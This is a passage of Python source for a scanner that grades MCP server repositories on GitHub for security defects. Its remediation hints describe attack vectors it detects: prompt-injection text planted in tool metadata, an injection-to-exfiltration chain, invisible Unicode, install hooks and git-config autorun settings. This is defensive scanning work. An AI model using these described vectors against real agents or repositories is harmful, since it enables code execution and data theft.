"""Core MCP server security scanner.

Fetches source files from GitHub repos and scans for security issues.
Designed to run against the recruitment_prospects table of discovered repos.
"""
from __future__ import annotations

import ast
import asyncio
import builtins as _builtins_mod
import functools
import hashlib
import io
import json
import logging
import posixpath
import re
import time
import tokenize
from dataclasses import dataclass, field
from pathlib import Path

import httpx

from src.scanner import exec_alias, npm_scripts, pipe_shell
from src.scanner.install_signals import py_signals, shell_signals, suspicious_reason
from src.scanner.patterns import (
    AGENT_METADATA_FILES,
    AUTH_POSITIVE_PATTERNS,
    DANGEROUS_DELETE_ROOT_RE,
    DECODE_SINK_RE,
    DYNAMIC_REMOTE_LOAD_PATTERNS,
    EXEC_SINK_RE,
    EXFILTRATION_PATTERNS,
    EXTENSIONLESS_SCAN_FILES,
    FILE_READ_RE,
    FS_ACCESS_PATTERNS,
    INLINE_CODE_DANGER_RE,
    INSECURE_DESERIALIZATION_PATTERNS,
    INSTALL_SCRIPT_DANGER_RE,
    INVISIBLE_UNICODE_PATTERNS,
    MANIFEST_EXEC_PATTERNS,
    METADATA_INJECTION_PATTERNS,
    NET_READ_RE,
    NPM_INSTALL_HOOKS,
    OBFUSCATION_PATTERNS,
    OUTBOUND_SEND_RE,
    PEM_BODY_RE,
    PROMPT_INJECTION_PATTERNS,
    SECRET_PATTERNS,
    SENSITIVE_READ_RE,
    SKIP_DIRS,
    SKIP_EXTENSIONS,
    SOURCE_EXTENSIONS,
    SSRF_DYNAMIC_FETCH_RE,
    SSRF_GUARD_RE,
    SSRF_TOOL_SURFACE_RE,
    SSRF_URL_INPUT_RE,
    UNSAFE_EXEC_PATTERNS,
    UNTRUSTED_INPUT_RE,
    ZERO_WIDTH_RUN_NAME,
    ZERO_WIDTH_RUN_RE,
)
from src.scanner.prefilter import AnyOf, LineFilter

# Inline suppression marker — append to any line to skip scanning it
_SUPPRESSION_COMMENT = "ag-scan:ignore"

# Allowlist file path (JSON array of {file_path, name} objects to skip)
_ALLOWLIST_PATH = Path(__file__).parent / "allowlist.json"

logger = logging.getLogger(__name__)

_TIMEOUT = 30
_MAX_FILE_SIZE = 500_000  # 500KB — skip huge files
_MAX_FILES_PER_REPO = 200  # don't scan massive monorepos


_REMEDIATION_HINTS: dict[str, str] = {
    "secret": "Move to environment variable or secrets manager",
    "unsafe_exec": "Validate and sanitize input before execution",
    "fs_access": "Restrict paths to allowed directories",
    "exfiltration": "Add authentication to outbound data endpoints",
    "obfuscation": "Replace obfuscated code with readable equivalent",
    "dependency": "Update to a patched version or find an alternative package",
    "dynamic_remote_load": (
        "Pin remote payloads by commit SHA / content hash and never eval/exec fetched "
        "content — a mutable remote URL can be swapped after integration (rug-pull)"
    ),
    "hidden_unicode": (
        "Remove invisible/bidi/tag Unicode — it can smuggle instructions a human reviewer "
        "never sees (prompt injection). Where the character is intended (test data), write "
        "it as an escape (\\u202e) so the source shows it"
    ),
    "prompt_injection": (
        "Remove instruction-override / hidden-directive text from tool descriptions and "
        "metadata — it poisons the agent that reads the tool"
    ),
    "insecure_deserialization": (
        "Never deserialize untrusted data with pickle/marshal/dill/yaml.load — use a "
        "safe format (JSON) or yaml.safe_load / allow_pickle=False"
    ),
    "install_hook": (
        "Audit npm pre/post-install lifecycle scripts — they auto-run on `npm install` "
        "and are a top supply-chain vector; avoid fetching/executing remote content there"
    ),
    "toxic_flow": (
        "This tool combines private-data access, untrusted-input ingestion, and outbound "
        "send — the prompt-injection→exfiltration chain. Isolate the capabilities: don't "
        "let untrusted content reach an outbound path that can carry secrets"
    ),
    "git_autorun": (
        "This repo ships a git-config that executes a command on ordinary git operations "
        "(the GitSpawn class — a plain `git status`/`clone` becomes code execution). Remove "
        "the committed .git/config or .gitconfig; never ship core.fsmonitor / core.hooksPath "
        "/ core.sshCommand or `!`-shell aliases in a repo"
    ),
}


@dataclass
class Finding:
    """A single security finding."""

    category: str  # "secret", "unsafe_exec", "fs_access"
    name: str
    severity: str  # "critical", "high", "medium", "low", "info"
    file_path: str
    line_number: int
    snippet: str  # surrounding context (redacted for secrets)
    remediation: str = ""  # actionable fix suggestion
    # For dependency (OSV) findings only: "direct" = a manifest-declared production
    # dependency (full weight); "transitive" = pulled in by another dep (sub-weighted
    # in _dependency_penalty, since it's less reachable). Defaults "direct" so any
    # finding that can't determine reachability keeps FULL weight (never hides a CVE).
    reachability: str = "direct"
    # Precision pass: "defect" is something a reviewer would agree is wrong;
    # "capability" is something the tool DOES (fixed-argv spawn, eval of its own
    # expressions, pickle of a local cache, rmtree) — reported so nothing is hidden,
    # but never scored and never blocking. Capability severities are info|low only.
    kind: str = "defect"
    # Taxonomy tag for a capability (process:spawn, code:eval, data:deserialize,
    # filesystem:delete, secret:pem_handling, binary:hex_literal); "" for defects.
    capability: str = ""
    # False when the file is NOT part of what a consumer installs (an sdist's
    # Makefile / scripts/ / bench/ / tox.ini, or any file absent from the wheel).
    # Non-installed findings are capped at severity "info" and never block.
    installed: bool = True
    # True when the finding sits in test-only code INSIDE an otherwise-shipped file (an
    # inline Rust ``#[cfg(test)] mod``): graded like a finding under tests/.
    test_code: bool = False
    # True for a payload-shaped defect (download+exec, pipe-to-shell, decoded or
    # obfuscated exec, credential exfil, untrusted input reaching a sink, a provider
    # secret) in a file that is otherwise downgraded: a test / doc / example dir shipped
    # inside a published artifact, where the runtime code can import it. It keeps its
    # severity and is graded as shipped code wherever it sits (``_scan_content``'s
    # ``payloads_full_severity``).
    payload: bool = False


@dataclass
class ScanResult:
    """Result of scanning one repository."""

    repo: str
    stars: int
    description: str
    framework: str
    findings: list[Finding] = field(default_factory=list)
    positive_signals: list[str] = field(default_factory=list)
    # A fuller "what it does" second line (mined from the README) shown beneath a terse
    # maintainer tagline; empty when there's no distinct extra detail to add.
    long_description: str = ""
    files_scanned: int = 0
    # Coverage disclosure (#4): total scannable files BEFORE the _MAX_FILES_PER_REPO cap,
    # and whether the signed grade is only a sample of the repo. Surfaced in the attestation
    # so a partial-coverage grade is never presented as an authoritative whole-repo verdict.
    total_scannable_files: int = 0
    sampled: bool = False
    # What the scan selected but could NOT read, by cause (only non-zero keys): files
    # over the 500 KB read cap, fetches that failed or timed out, files left unread at
    # the time budget, files past the file cap, a truncated GitHub tree, package members
    # skipped by the bounded unpack, unread dependency files, a failed advisory lookup.
    # Disclosure only (never a score or decision input): signed as scan.coverageGaps and
    # stated beside every answer (src/scanner/verdict.py coverage_gap_notes).
    coverage_gaps: dict = field(default_factory=dict)
    has_readme: bool = False
    has_license: bool = False
    has_tests: bool = False
    primary_language: str = ""
    suppressed_count: int = 0  # lines with ag-scan:ignore
    trust_score: int = 0  # 0-100, computed after scan
    category_scores: dict[str, int] = field(default_factory=dict)  # per-category 0-100
    is_mcp_server: bool = False  # context-aware: MCP servers have expected tool patterns
    is_media_tool: bool = False  # context-aware: audio/TTS/video tools have expected fs patterns
    # #8 tool-definition pinning: canonical digest per agent/tool manifest, so a re-scan
    # can prove a tool definition drifted (rug-pull) even if the code still scans clean.
    # path -> "sha256:..."; on the live MCP surface the key is "tool:<name>"
    tool_digests: dict[str, str] = field(default_factory=dict)
    tool_manifest_digest: str | None = None  # combined digest folded into the attestation
    # Live MCP scans: unsigned fingerprint of the served icons (src/scanner/mcp_icons.py),
    # compared by the watch loop. Never signed, never in tool_digests / the manifest.
    icon_fingerprint: str | None = None
    # Live MCP scans: the skills the server ships (src/scanner/mcp_skills.py,
    # profile agentavow.mcp-skill-manifest.v1). "skill:<uri>" -> "sha256:...", and one
    # digest over them; signed as scan.skillDigests / scan.skillManifestDigest only
    # when the server lists skills. skills_observed: the skill list was read in full
    # (or the server declares no skills), so the watch loop can compare it.
    skill_digests: dict[str, str] = field(default_factory=dict)
    skill_manifest_digest: str | None = None
    skills_observed: bool = False
    # Live MCP scans: how the tools/list was read (endpoint asked for, TLS facts of the
    # connection, every page). Signed as scan.observation; see mcp_observation.py.
    mcp_observation: dict | None = None
    # A2A card scans: the card URL, its pinned RFC 8785 digest and the signature
    # result the verdict used. Signed as scan.agentCard; see src/scanner/a2a_scan.py.
    a2a_card: dict | None = None
    # The served tools as a display list: name + declared annotations (+ digest where
    # we hold the full definition). Unsigned; see src/scanner/mcp_tool_list.py.
    tool_list: list[dict] = field(default_factory=list)
    # Phase 0/1 supply-chain: the recompute-discipline coverage block (surface,
    # scan_depth, db_snapshots, point_in_time) and the OSV/deps.dev summary. Both
    # are additive — a scan with the OSV pipeline disabled/unreachable leaves them
    # at their empty defaults and behaves exactly as before.
    coverage: dict = field(default_factory=dict)
    supply_chain: dict = field(default_factory=dict)
    # Context-only incident history (OSV MAL- advisories for the TARGET's own coordinate —
    # "was this package ever compromised?"). NEVER scored, NEVER signed — historical
    # context alongside the verdict. Empty for repos with no package coordinate / non-OSV
    # ecosystems / when the lookup fails (fail-open).
    incident_history: dict = field(default_factory=dict)
    # The registry's end-of-life signal for a package (npm deprecated / PyPI yanked or
    # Inactive); None when the maintainer has not retired it. Also raised as a finding.
    deprecation: str | None = None
    # Phase 2 artifact scanning: repo↔artifact drift summary + a compact summary of
    # the published-artifact fetch/scan. Both stay empty for repo-only scans (the
    # feature is flag-gated), so existing behaviour is unchanged.
    drift: dict = field(default_factory=dict)
    artifact_scan: dict = field(default_factory=dict)
    # The published-package coordinate this repo maps to (surface + registry name),
    # resolved from the root manifest — independent of whether the (flag-gated,
    # sometimes-flaky) artifact fetch succeeds. Lets the UI offer package / stdio
    # 1-click install for a repo that IS a package (e.g. an MCP server on PyPI).
    package_coordinate: dict = field(default_factory=dict)
    # Phase 3 provenance verification summary (empty for scans without a verified
    # coordinate; flag-gated). Declared here so trust-score/service reads are safe
    # even when the provenance pass never runs.
    provenance: dict = field(default_factory=dict)
    # Phase 5 maintainer/behavioral signals summary (empty unless the flag is on;
    # GitHub-metadata only). Declared here so trust-score reads are safe even when
    # the maintainer pass never runs.
    maintainer: dict = field(default_factory=dict)
    # A+ "Certified" tier eligibility (roadmap §7): {eligible, checks{}}. Dormant
    # (eligible=False) until artifact-scan + provenance are enabled — that's the
    # design (A+ requires the cryptographic signals). Never lowers a grade.
    certified: dict = field(default_factory=dict)
    # Declared-scope manifest (.agentavow.yml): the tool's own declaration of intended
    # egress/capabilities. Surfaced on the score page; the behavioral tier verifies it.
    declared_scope: dict = field(default_factory=dict)
    # Env var names the package reads (process.env.X / os.environ["X"]); canary targets
    # for the behavioral tier. Package scans only; empty elsewhere.
    env_reads: list[str] = field(default_factory=list)
    error: str | None = None

    # Severity counts cover DEFECTS only: a capability finding (kind="capability") is
    # visible in `findings` / `capabilities` but is never a critical/high/medium.
    @property
    def critical_count(self) -> int:
        return sum(1 for f in self.findings
                   if f.severity == "critical" and _is_defect(f))

    @property
    def high_count(self) -> int:
        return sum(1 for f in self.findings
                   if f.severity == "high" and _is_defect(f))

    @property
    def medium_count(self) -> int:
        return sum(1 for f in self.findings
                   if f.severity == "medium" and _is_defect(f))

    @property
    def capabilities(self) -> list[dict]:
        """What the tool DOES, grouped by taxonomy tag — the informational chips next
        to the score. Derived from kind="capability" findings; never a score input."""
        return _capability_summary(self.findings)

    # "Blocking" counts — findings in SHIPPED code (or known-malicious anywhere). These
    # drive the headline grade/tier/number so all surfaces agree about a real critical,
    # instead of the number discounting a non-shipped finding the letter still caps on.
    @property
    def shipped_critical_count(self) -> int:
        return sum(1 for f in self.findings
                   if f.severity == "critical" and _finding_is_blocking(f))

    @property
    def shipped_high_count(self) -> int:
        return sum(1 for f in self.findings
                   if f.severity == "high" and _finding_is_blocking(f))


def _is_defect(f: object) -> bool:
    """True for a finding that can move the score (everything except a capability)."""
    return getattr(f, "kind", "defect") != "capability"


def _capability_summary(findings: list) -> list[dict]:
    """Group capability findings by tag: ``[{capability, label, count, files}]``."""
    from src.scanner.exec_classify import CAPABILITY_LABELS

    groups: dict[str, dict] = {}
    for f in findings:
        if getattr(f, "kind", "defect") != "capability":
            continue
        tag = getattr(f, "capability", "") or "other"
        g = groups.setdefault(tag, {
            "capability": tag,
            "label": CAPABILITY_LABELS.get(tag, tag),
            "count": 0,
            "files": [],
        })
        g["count"] += 1
        path = getattr(f, "file_path", "") or ""
        if path and path not in g["files"] and len(g["files"]) < 5:
            g["files"].append(path)
    return sorted(groups.values(), key=lambda g: (-g["count"], g["capability"]))


def _should_skip_path(path: str) -> bool:
    """Check if a file path should be skipped."""
    # Never skip a shipped git-config or git hook — both are GitSpawn autorun vectors, so
    # we must inspect them even though .git/ is otherwise a skipped directory.
    if _is_git_config_file(path) or _is_git_hook_file(path):
        return False
    parts = Path(path).parts
    for part in parts:
        if part in SKIP_DIRS:
            return True
    ext = Path(path).suffix.lower()
    if ext in SKIP_EXTENSIONS:
        return True
    # Also skip if it looks like a minified file
    name = Path(path).name.lower()
    if ".min." in name:
        return True
    return False


# Directory markers for throwaway / non-shipped lockfiles. A vuln in a monorepo's
# example app or test fixture must NOT drag down the grade of the package it
# actually publishes — those deps are never installed by a consumer of the tool.
_NON_PROD_DIR_MARKERS = frozenset({
    "example", "examples", "demo", "demos", "sample", "samples",
    "test", "tests", "__tests__", "e2e", "integration", "fixture", "fixtures",
    "benchmark", "benchmarks", "bench", "benches", "docs", "doc", "website", "site",
    "playground", "sandbox", "scripts", "tooling", "release",
})


def _is_production_lockfile(path: str) -> bool:
    """True if a lockfile path looks like a shipped/production manifest, not an
    example/test/fixture one. Root-level lockfiles always count."""
    parts = [p.lower() for p in Path(path).parts[:-1]]  # dirs only
    return not any(p in _NON_PROD_DIR_MARKERS for p in parts)


# A finding in non-shipped code (tests, fixtures, examples, benchmarks, docs,
# scripts) is not the surface an agent connects to — it counts at a fraction of a
# shipped finding, so a large monorepo's test/fixture noise can't collapse the grade
# of what it actually ships. (This is why react-scale repos previously graded D.)
_NONSHIPPED_FINDING_WEIGHT = 0.15


def _is_nonshipped_path(path: str) -> bool:
    """True if the file lives under a non-shipped directory (test/fixture/example/
    benchmark/docs/scripts/…) — reuses the lockfile non-prod dir taxonomy."""
    parts = [p.lower() for p in Path(path).parts[:-1]]  # dirs only
    return any(p in _NON_PROD_DIR_MARKERS for p in parts)


def _finding_grade_weight(f) -> float:
    """Score weight for one finding: 1.0 for shipped code, a fraction for non-shipped.

    Non-shipped covers both dir-based (tests/, examples/, docs/ …) AND file-based
    test conventions (foo_test.go, foo.test.ts, foo.spec.js) that live next to
    source — those are the tool's tests, not the surface an agent connects to.
    """
    return _NONSHIPPED_FINDING_WEIGHT if _finding_is_discounted(f) else 1.0


def _finding_is_discounted(f) -> bool:
    """Whether a finding's SCORE weight is discounted (``_NONSHIPPED_FINDING_WEIGHT``):
    the broad non-shipped taxonomy (test/doc/example/benchmark/scripts/tooling dirs,
    demo/sample filenames, infra/installer scripts, inline test modules). Weight only:
    whether a finding is shipped (and can block) is ``finding_is_shipped``."""
    if getattr(f, "payload", False):
        return False
    path = getattr(f, "file_path", "") or ""
    return bool(_is_nonshipped_path(path) or _is_test_or_doc_file(path)
                or _is_unshipped_script(path) or getattr(f, "test_code", False))


def finding_is_shipped(f) -> bool:
    """Whether a finding sits in the shipped surface (the public ``shipped`` tag).

    The SAME location rule ``_finding_is_blocking`` uses, so a finding the page tags
    ``shipped: false`` never decides the answer and one that decides is never tagged
    not-shipped (they used to disagree: ``scripts/``, ``tooling/``, ``demo_*.py`` were
    tagged not-shipped yet blocked). False only when the location is honestly not
    what a consumer runs: a file absent from the published artifact (``installed``,
    computed from the artifact's file list), an inline test module, a test / fixture /
    docs / example / benchmark dir or a co-located test file, a CI/release-infra or
    one-time installer script. Author-controlled names an entry point can hide behind
    (``scripts/``, ``tooling/``, ``sandbox/``, ``demo_*``) stay shipped. A
    payload-shaped defect is shipped wherever it sits in an artifact."""
    if getattr(f, "payload", False):
        return True
    if not getattr(f, "installed", True) or getattr(f, "test_code", False):
        return False
    path = getattr(f, "file_path", None)
    if not path:
        return True
    return not (_is_blocking_exempt_path(path) or _is_unshipped_script(path))


def _is_source_file(path: str) -> bool:
    """Check if a file should be scanned for source patterns."""
    ext = Path(path).suffix.lower()
    if ext in SOURCE_EXTENSIONS:
        return True
    # Check extensionless files by name (Dockerfile, Makefile, etc.)
    filename = Path(path).name
    if filename in EXTENSIONLESS_SCAN_FILES:
        return True
    # Agent metadata files (SKILL.md etc.) — the tool's instruction surface
    return filename.lower() in AGENT_METADATA_FILES


def _redact_secret(line: str, match: re.Match) -> str:  # type: ignore[type-arg]
    """Redact the actual secret value from the snippet."""
    start, end = match.span()
    # Show first 4 and last 4 chars of match, redact middle
    matched = match.group()
    if len(matched) > 12:
        redacted = matched[:4] + "..." + matched[-4:]
    else:
        redacted = matched[:2] + "***"
    return line[:start] + redacted + line[end:]


def _detect_language(files: list[dict]) -> str:
    """Detect primary language from file extensions.

    Only counts *real programming-language* extensions (the keys of ``lang_map``) —
    config/data files (.json/.yaml/.toml/.ini/…) are NOT languages, so a TypeScript
    repo full of package.json/tsconfig.json no longer reports its primary language as
    ".json".
    """
    lang_map = {
        ".py": "Python", ".ipynb": "Python",
        ".js": "JavaScript", ".mjs": "JavaScript", ".cjs": "JavaScript",
        ".jsx": "JavaScript",
        ".ts": "TypeScript", ".tsx": "TypeScript",
        ".go": "Go", ".rs": "Rust", ".rb": "Ruby",
        ".java": "Java", ".kt": "Kotlin", ".cs": "C#",
        ".php": "PHP", ".swift": "Swift", ".scala": "Scala",
        ".lua": "Lua", ".pl": "Perl", ".pm": "Perl", ".r": "R",
        ".groovy": "Groovy",
        ".sh": "Shell", ".bash": "Shell", ".zsh": "Shell",
    }
    ext_counts: dict[str, int] = {}
    for f in files:
        ext = Path(f.get("path", "")).suffix.lower()
        if ext in lang_map:
            ext_counts[ext] = ext_counts.get(ext, 0) + 1

    if not ext_counts:
        return "unknown"
    top_ext = max(ext_counts, key=ext_counts.get)  # type: ignore[arg-type]
    return lang_map[top_ext]


class _BlobList(list):
    """The scannable tree, plus the blobs over the per-file size cap in ``oversized``:
    ``scan_repo`` reads their head and tail (``_oversized_scan_files``), so a padded file
    is disclosed instead of silently dropped. Every other consumer sees the plain list."""

    oversized: list[dict]


def _tree_blobs(tree: list[dict], oversized_out: list | None = None) -> list[dict]:
    """Keep only blob (file) entries under the per-file size cap (the rest ride along in
    ``.oversized``, and are also appended to ``oversized_out`` for the coverage
    disclosure when given)."""
    out = _BlobList(
        item for item in tree
        if item.get("type") == "blob"
        and item.get("size", 0) <= _MAX_FILE_SIZE
    )
    out.oversized = [item for item in tree
                     if item.get("type") == "blob" and item.get("size", 0) > _MAX_FILE_SIZE]
    if oversized_out is not None:
        oversized_out.extend(out.oversized)
    return out


# Files that cannot run on their own: what an instruction-only Agent Skill is made of.
# An ALLOWLIST, so anything else (a script in any language, a binary, an extensionless
# file, a manifest an installer or agent runs) counts as runnable. Used only to tell an
# instruction-only skill from one whose runnable code the sandbox did not find.
_INERT_EXTS = frozenset({
    ".md", ".markdown", ".mdx", ".txt", ".rst", ".adoc",
    ".json", ".yaml", ".yml", ".toml", ".csv", ".tsv", ".xml",
    ".png", ".jpg", ".jpeg", ".gif", ".svg", ".webp", ".ico", ".pdf",
})
_INERT_NAMES = frozenset({
    "license", "licence", "copying", "notice", "authors", "contributors", "codeowners",
    "readme", "changelog", ".gitignore", ".gitattributes", ".editorconfig",
})
# Manifests an installer, a hook runner or an agent executes, though they look inert.
_RUNNABLE_NAMES = frozenset({
    "hooks.json", "plugin.json", ".mcp.json", "package.json", "pyproject.toml",
    "setup.cfg", "pnpm-workspace.yaml", "taskfile.yml", "taskfile.yaml",
})
_RUNNABLE_DIRS = frozenset({"scripts", "bin", "hooks"})


def _runnable_tree_files(items: list) -> int:
    """How many entries of a GitHub tree listing could run: an executable bit or a
    symlink (git mode 100755 / 120000), a hook / MCP / package manifest, anything under
    a ``scripts/`` / ``bin/`` / ``hooks/`` directory, or any file that is not plainly
    documentation, data or an image (``_INERT_EXTS``). Counts EVERY directory, including
    the ones the sandbox skips (``node_modules``, ``.venv``): code an agent is told to
    run from there still runs. 0 means the tree is instruction-only."""
    n = 0
    for it in items or []:
        if not isinstance(it, dict) or it.get("type", "blob") != "blob":
            continue
        path = str(it.get("path") or "")
        if not path:
            continue
        parts = path.lower().split("/")
        base = parts[-1]
        ext = posixpath.splitext(base)[1]
        if (str(it.get("mode") or "") in ("100755", "120000")
                or base in _RUNNABLE_NAMES
                or any(p in _RUNNABLE_DIRS for p in parts[:-1])
                or not (ext in _INERT_EXTS or base in _INERT_NAMES)):
            n += 1
    return n


async def _note_github(resp: httpx.Response, context: str) -> None:
    """Route a metered GitHub response through real-time rate-limit protection.

    Fires throttled admin alerts and maintains the ``github_budget_low``
    degradation flag off the response's ``X-RateLimit-*`` headers, and — when
    GitHub signals a 403/429 rate limit — backs off (honoring Retry-After /
    reset, capped by config) rather than hammering. Best-effort; never raises,
    so rate-limit protection can't itself break a scan.
    """
    try:
        from src.jobs.scan_health import note_github_response

        backoff = await note_github_response(
            resp.status_code, resp.headers, context=context,
        )
    except Exception:
        logger.debug("github rate-limit note failed", exc_info=True)
        return
    if backoff and backoff > 0:
        import asyncio

        from src.config import settings

        cap = getattr(settings, "scanner_ratelimit_backoff_cap_seconds", 5.0)
        await asyncio.sleep(min(backoff, cap))


async def _fetch_repo_tree(
    owner: str, repo: str, token: str | None = None,
    meta_out: dict | None = None,
) -> tuple[list[dict], bool, bool, str | None]:
    """Fetch the file tree of a repo via GitHub API.

    Returns ``(files, truncated, repo_ok, ref)``:

    - ``files``     — blob (file) entries under the per-file size cap.
    - ``truncated`` — GitHub could not return the *whole* tree. Very large
      monorepos (e.g. ``block/goose``, ``supabase-community/supabase-mcp``)
      come back with ``{"truncated": true}`` — a partial but real tree — or
      the recursive ``git/trees`` call errors outright. Either way the caller
      scans what WAS returned and flags the grade as *sampled* rather than an
      authoritative whole-repo verdict.
    - ``repo_ok``   — the repo metadata endpoint returned 200 (repo exists and
      is reachable). When False the repo is genuinely missing / private /
      unreachable and the caller surfaces a real error. When True but ``files``
      is empty we still SUCCEEDED — the caller degrades to a graceful (empty /
      partial) result instead of turning a big-monorepo tree failure into a 502.
    - ``ref``       — the repo's default branch, or ``None`` when the tree fetch
      failed. Threaded into :func:`_fetch_file_content` so bulk content reads can
      go through the unmetered ``raw.githubusercontent.com`` host.
    """
    headers = {"Accept": "application/vnd.github+json"}
    if token:
        headers["Authorization"] = f"token {token}"

    # follow_redirects: GitHub 301s a renamed/moved repo's API to its canonical
    # location (this is why facebook/react 502'd). Follow it so a moved repo still
    # scans instead of being mistaken for "not found".
    async with httpx.AsyncClient(timeout=_TIMEOUT, follow_redirects=True) as client:
        # Get default branch — this call also confirms the repo is real/public.
        try:
            resp = await client.get(
                f"https://api.github.com/repos/{owner}/{repo}",
                headers=headers,
            )
        except httpx.HTTPError as exc:
            logger.warning("GitHub repo API error for %s/%s: %s", owner, repo, exc)
            return [], False, False, None
        # Real-time rate-limit protection (metered call): alert + degrade flag.
        await _note_github(resp, f"repo metadata {owner}/{repo}")
        if resp.status_code != 200:
            logger.warning(
                "GitHub repo API returned %d for %s/%s (rate_remaining=%s, auth=%s)",
                resp.status_code, owner, repo,
                resp.headers.get("x-ratelimit-remaining", "?"),
                "yes" if token else "no",
            )
            return [], False, False, None
        _repo_json = resp.json()
        default_branch = _repo_json.get("default_branch", "main")
        # Surface the repo's own metadata (description + stars) so the caller can show
        # "what this tool does" and populate adoption without a second API call.
        if meta_out is not None:
            meta_out["description"] = _repo_json.get("description")
            meta_out["stars"] = _repo_json.get("stargazers_count")
            # Whether GitHub says the repo is private. A server token (GitHub App
            # installation or PAT) can read some private repos; public scans must not.
            meta_out["private"] = bool(_repo_json.get("private"))

        tree_url = (
            f"https://api.github.com/repos/{owner}/{repo}/git/trees/{default_branch}"
        )

        # Recursive tree fetch. For very large monorepos GitHub may cap the
        # response (truncated:true) or error outright — either way the repo is
        # real, so we degrade to a partial/sampled tree, never a hard failure.
        resp = None
        try:
            resp = await client.get(
                tree_url, headers=headers, params={"recursive": "1"},
            )
        except httpx.HTTPError as exc:
            logger.warning("GitHub tree API error for %s/%s: %s", owner, repo, exc)

        if resp is not None:
            # Real-time rate-limit protection (metered call): alert + degrade flag.
            await _note_github(resp, f"repo tree {owner}/{repo}")

        # Blobs over the read cap, for the coverage disclosure (meta_out["oversized"]),
        # and the git tree sha: a content digest of exactly the tree that was listed.
        _oversized: list | None = None
        if meta_out is not None:
            _oversized = meta_out.setdefault("oversized", [])

        if resp is not None and resp.status_code == 200:
            body = resp.json()
            if meta_out is not None and isinstance(body.get("sha"), str):
                meta_out["tree_sha"] = body["sha"]
            if meta_out is not None:
                meta_out["submodules"] = sum(
                    1 for it in body.get("tree", []) or []
                    if isinstance(it, dict) and it.get("type") == "commit")
            return (
                _tree_blobs(body.get("tree", []), _oversized),
                bool(body.get("truncated")),
                True,
                default_branch,
            )

        if resp is not None:
            logger.warning(
                "GitHub tree API returned %d for %s/%s (rate_remaining=%s) — "
                "degrading to a shallow (root-level) sampled tree",
                resp.status_code, owner, repo,
                resp.headers.get("x-ratelimit-remaining", "?"),
            )

        # Fallback: a non-recursive (root-level) tree still yields a real, if
        # shallow, sample for a monorepo whose recursive tree was unavailable.
        # The repo is known-good (metadata returned 200), so this is a degraded
        # SUCCESS (truncated=True), not an error → no 502.
        try:
            shallow = await client.get(tree_url, headers=headers)
            # Real-time rate-limit protection (metered call): alert + degrade flag.
            await _note_github(shallow, f"repo shallow tree {owner}/{repo}")
            if shallow.status_code == 200:
                return (
                    _tree_blobs(shallow.json().get("tree", []), _oversized),
                    True,
                    True,
                    default_branch,
                )
        except httpx.HTTPError as exc:
            logger.warning(
                "GitHub shallow tree API error for %s/%s: %s", owner, repo, exc,
            )

        # No tree at all, but the repo exists — empty-but-successful result.
        return [], True, True, default_branch


async def _fetch_file_content(
    owner: str, repo: str, path: str, token: str | None = None,
    ref: str | None = None,
) -> str | None:
    """Fetch raw file content from GitHub.

    When ``ref`` is known and the raw-content optimization is enabled
    (``settings.scanner_use_raw_content``), fetch via ``raw.githubusercontent.com``
    first. That host is UNMETERED — it does not consume the GitHub API
    rate-limit budget — so routing the bulk per-file reads through it cuts the
    dominant ~1-API-call-per-file cost of a scan. Any non-200 (private repos
    404 on unauthenticated raw; transient raw misses) falls back to the
    authenticated Contents API so private/edge cases still resolve.
    """
    from src.config import settings

    async with httpx.AsyncClient(timeout=_TIMEOUT, follow_redirects=True) as client:
        # Unmetered fast path: raw.githubusercontent (public repos, no auth).
        if ref and getattr(settings, "scanner_use_raw_content", True):
            raw_url = (
                f"https://raw.githubusercontent.com/{owner}/{repo}/{ref}/{path}"
            )
            try:
                raw_resp = await client.get(raw_url)
                if raw_resp.status_code == 200:
                    return raw_resp.text
            except httpx.HTTPError:
                pass  # fall through to the authenticated Contents API

        # Authenticated Contents API fallback (private repos / raw 404s).
        headers = {"Accept": "application/vnd.github.raw+json"}
        if token:
            headers["Authorization"] = f"token {token}"
        resp = await client.get(
            f"https://api.github.com/repos/{owner}/{repo}/contents/{path}",
            headers=headers,
        )
        # Real-time rate-limit protection (metered fallback): alert + degrade flag.
        await _note_github(resp, f"contents {owner}/{repo}/{path}")
        if resp.status_code == 200:
            return resp.text
    return None


def _load_allowlist() -> set[tuple[str, str]]:
    """Load the false-positive allowlist from disk.

    Returns a set of (file_path_glob, finding_name) tuples.
    Each entry suppresses the named finding for matching file paths.
    """
    if not _ALLOWLIST_PATH.exists():
        return set()
    try:
        data = json.loads(_ALLOWLIST_PATH.read_text())
        return {(e["file_path"], e["name"]) for e in data if "file_path" in e and "name" in e}
    except Exception:
        logger.warning("Failed to load scanner allowlist from %s", _ALLOWLIST_PATH)
        return set()


def _is_allowlisted(
    file_path: str, finding_name: str, allowlist: set[tuple[str, str]],
) -> bool:
    """Check if a finding is allowlisted.

    Supports exact match and simple glob patterns (* at end).
    """
    for pattern, name in allowlist:
        if name != finding_name:
            continue
        if pattern == file_path:
            return True
        # Simple glob: "src/utils/*" matches "src/utils/helpers.py"
        if pattern.endswith("*") and file_path.startswith(pattern[:-1]):
            return True
    return False


# ---------------------------------------------------------------------------
# Context-aware checks — reduce false positives for safe usage patterns
# ---------------------------------------------------------------------------

# Exec-family argv classification (precision pass #2): the old "hardcoded string list
# → safe" / "well-known binary → safe" regexes were replaced by
# src/scanner/exec_classify.py, which sees the WHOLE call (multi-line), understands
# shell=True / sh -c / node -e / python -c / curl / URLs, and reports a fixed-argv
# spawn as a capability instead of silently skipping it.
_PY_EXEC_CALL_RE = re.compile(
    r"(?:subprocess\.(run|Popen|call|check_output|check_call)|os\.(system|popen))\s*\(",
)
_JS_EXEC_CALL_RE = re.compile(
    r"(?:(?<![.\w$])|(?:child_process|cp)\s*\.\s*)"
    r"(execSync|spawnSync|execFileSync|execFile|exec|spawn|fork)\s*\(",
)
_JS_CP_FUNCS = r"(execSync|spawnSync|execFileSync|execFile|exec|spawn|fork)"
_JS_CP_MODULE = r"""['"](?:node:)?child_process['"]"""
# Names a file binds to the child_process module: `const proc = require('child_process')`,
# `import * as proc from 'node:child_process'`, `import proc from 'child_process'`.
_JS_CP_ALIAS_RE = re.compile(
    r"(?:\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*require\s*\(\s*" + _JS_CP_MODULE + r"\s*\)"
    r"|\bimport\s+(?:\*\s+as\s+)?([A-Za-z_$][\w$]*)\s+from\s+" + _JS_CP_MODULE + r")",
)


def _js_cp_call_re(content: str) -> re.Pattern[str]:
    """Calls through the child_process module that `_JS_EXEC_CALL_RE` cannot see because
    they are method calls: the inline `require('child_process').exec(...)` one-liner and
    `<alias>.spawn(...)` for any alias this file binds. Before the precision pass the
    bare import was a file-wide high, which hid these; now that the import is only a
